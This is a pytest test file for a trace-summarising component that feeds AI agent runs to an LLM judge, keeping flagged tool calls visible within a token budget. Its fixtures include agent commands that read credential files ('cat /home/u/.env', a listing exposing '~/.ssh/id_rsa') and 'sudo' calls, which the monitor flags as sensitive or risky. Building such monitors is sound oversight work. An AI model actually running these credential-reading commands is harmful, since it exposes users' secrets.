    assert result.render_hints["step0002"]["reasoning"] == "full"
    text = summarize_for_judge(result)
    assert "[LLM my-model] span=step0002 (check)" in text and "STEP-2 long analysis" in text


def test_flagged_spans_come_first_for_the_budget():
    spans = [
        {"span_id": "llm1", "trace_id": "t", "name": "chat", "kind": "LLM", "attributes": {"x": "y" * 500}},
        {"span_id": "ret1", "trace_id": "t", "name": "retrieve", "kind": "RETRIEVER", "attributes": {"x": "y" * 500}},
    ]
    result = select_spans(spans, token_budget=700, span_flags=lambda span: ["look"] if span["kind"] == "LLM" else [])
    assert [s["span_id"] for s in result.selected] == ["llm1"]


def test_tool_readers_ignore_other_spans():
    llm = {"kind": "LLM", "attributes": {"input.value": "my secret prompt", "output.value": "reply"}}
    assert tool_command(llm) == "" and tool_output(llm) == ""
    assert default_span_flags(llm) == []


def test_agent_task_and_answer_already_in_the_conversation_are_named_not_repeated():
    task = "Fix the failing build in /src and make all unit tests pass, then report back."
    answer = "Analysis: the build passes now and every unit test is green after the fix."
    spans = _flow(final_answer=answer)
    spans[0]["attributes"]["gen_ai.input.messages"] = _messages(("user", [{"type": "text", "content": task}]))
    conversation = f"USER:\n{task}\n\nASSISTANT:\n{answer}"
    text = summarize_for_judge(select_spans(spans), conversation=conversation)
    assert "input: the task shown in the conversation above" in text
    assert "output: the final reply shown in the conversation above" in text
    assert task not in text and answer not in text
    # The last model call points to the conversation too, not to the agent span.
    assert "[LLM] span=step0003 output: the final reply shown in the conversation above" in text
    # Without the conversation, both are shown.
    plain = summarize_for_judge(select_spans(spans))
    assert task in plain and answer in plain


def test_failed_call_that_also_reveals_a_path_shows_both_lines():
    output = ("x\n" * 300 + "drwx 2 root root /home/u/.ssh/id_rsa\n" + "y\n" * 300
              + "bash: file: command not found\n" + "z\n" * 300)
    text = summarize_for_judge(select_spans([_tool("both0001", "b", {"cmd": "ls -R ~"}, output)]))
    assert "result (error and matching lines of" in text
    assert "/home/u/.ssh/id_rsa" in text and "command not found" in text


# ---------------------------------------------------------------------------
# scale: long runs keep flagged calls and the run's shape within the budget
# ---------------------------------------------------------------------------

def _long_run(steps=400, calls=3):
    spans = [{"span_id": "agentlng", "trace_id": "f" * 32, "name": "invoke_agent helper", "kind": "INTERNAL",
              "status": "OK", "start_time": 0,
              "attributes": {"gen_ai.operation.name": "invoke_agent",
                             "gen_ai.input.messages": _messages(("user", [{"type": "text", "content": "Fix it."}])),
                             "gen_ai.output.messages": _messages(("assistant", [{"type": "text", "content": "Done."}]))}}]
    n = 0
    for step in range(steps):
        spans.append(_step(f"s{step:07d}", f"Plan: step {step} " + "r" * 100, 10 * step + 1))
        for _ in range(calls):
            command = {150 * calls + 1: "cat /home/u/.env", 300 * calls: "python3 broken.py"}.get(n, f"cat f{n}.txt")
            output = "Traceback (most recent call last):\nKeyError: 'x'" if "broken" in command else "x" * 400
            call = _tool(f"c{n:07d}", f"c{n}", {"keystrokes": command + "\n"}, output)
            call["start_time"] = 10 * step + 2
            spans.append(call)
            n += 1
    return spans


def test_long_run_scales_within_the_budget():
    import time

    spans = _long_run()
    started = time.perf_counter()
    result = select_spans(spans, token_budget=DEFAULT_JUDGE_TRACE_EVIDENCE_BUDGET)
    text = summarize_for_judge(result)
    assert time.perf_counter() - started < 5
    assert len(text) <= DEFAULT_JUDGE_TRACE_EVIDENCE_BUDGET * 1.1
    hints = result.render_hints
    # Flagged calls in the middle of the run are shown in full.
    assert hints["c0000451"]["view"] == "full" and hints["c0000451"]["flags"] == ["sensitive path"]
    assert hints["c0000900"]["view"] == "full" and "error" in hints["c0000900"]["flags"]
    assert "KeyError: 'x'" in text
    # The rest of the run is summarized in stretches, not dropped.
    assert not result.elided
    assert re.search(r"- \(steps \d+–\d+ summarized\) \d+ model call\(s\), \d+ tool call\(s\) \(cat ×\d+", text)
    # The step leading to a sensitive call keeps its reasoning.
    assert "step 150 rrr" in text


def test_summary_counts_flags_it_hides():
    spans = _long_run(steps=200)
    # Many flagged calls of one kind: some only counted in summaries.
    for span in spans:
        if span["span_id"].startswith("c") and int(span["span_id"][1:]) % 7 == 0:
            span["attributes"]["gen_ai.tool.call.arguments"] = json.dumps({"keystrokes": "sudo ls\n"})
    result = select_spans(spans, token_budget=8000)
    text = summarize_for_judge(result)
    assert re.search(r"flags: risky command ×\d+ \(e\.g\. span=c\d+\)", text)
    # Each label's first and last call is shown in full.
    risky = [s["span_id"] for s in spans if "sudo" in str(s["attributes"].get("gen_ai.tool.call.arguments"))]
    assert result.render_hints[risky[0]]["view"] == "full" and result.render_hints[risky[-1]]["view"] == "full"
